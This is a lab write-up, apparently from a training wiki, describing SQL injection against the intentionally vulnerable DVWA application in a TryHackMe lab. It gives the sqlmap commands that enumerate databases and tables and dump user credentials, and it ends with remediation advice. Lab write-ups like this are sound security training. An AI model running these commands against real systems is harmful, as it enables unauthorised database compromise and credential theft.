---
#### 🧭 Objectives
- Identify and exploit SQL injection vulnerabilities in a deliberately insecure web application.  
- Capture session cookies and analyze HTTP traffic.  
- Use sqlmap to enumerate databases, tables, and columns.  
- Extract sensitive data from the backend using automated tools.  
- Understand the impact of low-security configurations and tool capabilities.

---

#### 🧠 Skills Explored
- **Web application reconnaissance** using Burp Suite.  
- **Session hijacking and cookie analysis** for authenticated access.  
- **SQL injection exploitation** with sqlmap.  
- **Database enumeration and data extraction** from vulnerable endpoints.  
- **Security level manipulation** to simulate real-world attack surfaces.  
- **Command-line automation** for non-interactive exploitation.

---

#### 🛠️ Tools Overview
- `Burp Suite` → captured HTTP requests and session cookies.  
- `sqlmap` → automated SQL injection and data extraction.  
- `DVWA` → vulnerable web application for testing.  
- `TryHackMe` → hosted lab environment.  
- `Browser` → manual login and security level configuration.

---

#### 🔄 Steps to Remember

1. **Environment Setup**
   - Launched DVWA via TryHackMe at IP: `10.10.66.189`.  
   - Logged in with default credentials.  
   - Set DVWA security level to **Low** to simplify exploitation.

2. **Session Capture**
   - Used Burp Suite to intercept traffic and extract session cookie:  
     ```
     PHPSESSID=...; security=low
     ```

3. **SQL Injection with sqlmap**
   - **Enumerate Databases**  
     ```bash
     sqlmap -u "http://10.10.66.189/vulnerable.php?id=1" \
       --cookie="PHPSESSID=...; security=low" --dbs --batch
     ```
     - Discovered multiple databases including `dvwa`.

   - **List Tables in dvwa**  
     ```bash
     sqlmap -u "http://10.10.66.189/vulnerable.php?id=1" \
       --cookie="PHPSESSID=...; security=low" -D dvwa --tables --batch
     ```

   - **List Columns in users Table**  
     ```bash
     sqlmap -u "http://10.10.66.189/vulnerable.php?id=1" \
       --cookie="PHPSESSID=...; security=low" -D dvwa -T users --columns --batch
     ```

   - **Dump User Data**  
     ```bash
     sqlmap -u "http://10.10.66.189/vulnerable.php?id=1" \
       --cookie="PHPSESSID=...; security=low" -D dvwa -T users --dump --batch
     ```
     - Extracted usernames and password hashes.

4. **Analysis**
   - DVWA’s low-security mode allowed full SQL injection exploitation.  
   - sqlmap automated the entire attack chain from enumeration to data exfiltration.  
   - Burp Suite was essential for capturing cookies and validating requests.

5. **Reporting**
   - **Finding:** SQL injection vulnerability in `id` parameter.  
   - **Risk:** Full database compromise and credential exposure.  
   - **Remediation:** Sanitize inputs, use prepared statements, and avoid exposing session cookies.

---

## ✅ Summary
This lab demonstrated a complete SQL injection workflow:  
- **Captured session cookies** with Burp Suite.  
- **Enumerated and extracted data** using sqlmap.  
- **Exploited DVWA’s low-security configuration** to simulate real-world attack scenarios.  

The exercise highlighted the importance of secure coding practices and how easily automation tools can exploit weak configurations.

---
> ← [Back to Home](Home) | [Next → Cyber Games UK Labs: Data Leak](Data-Leak)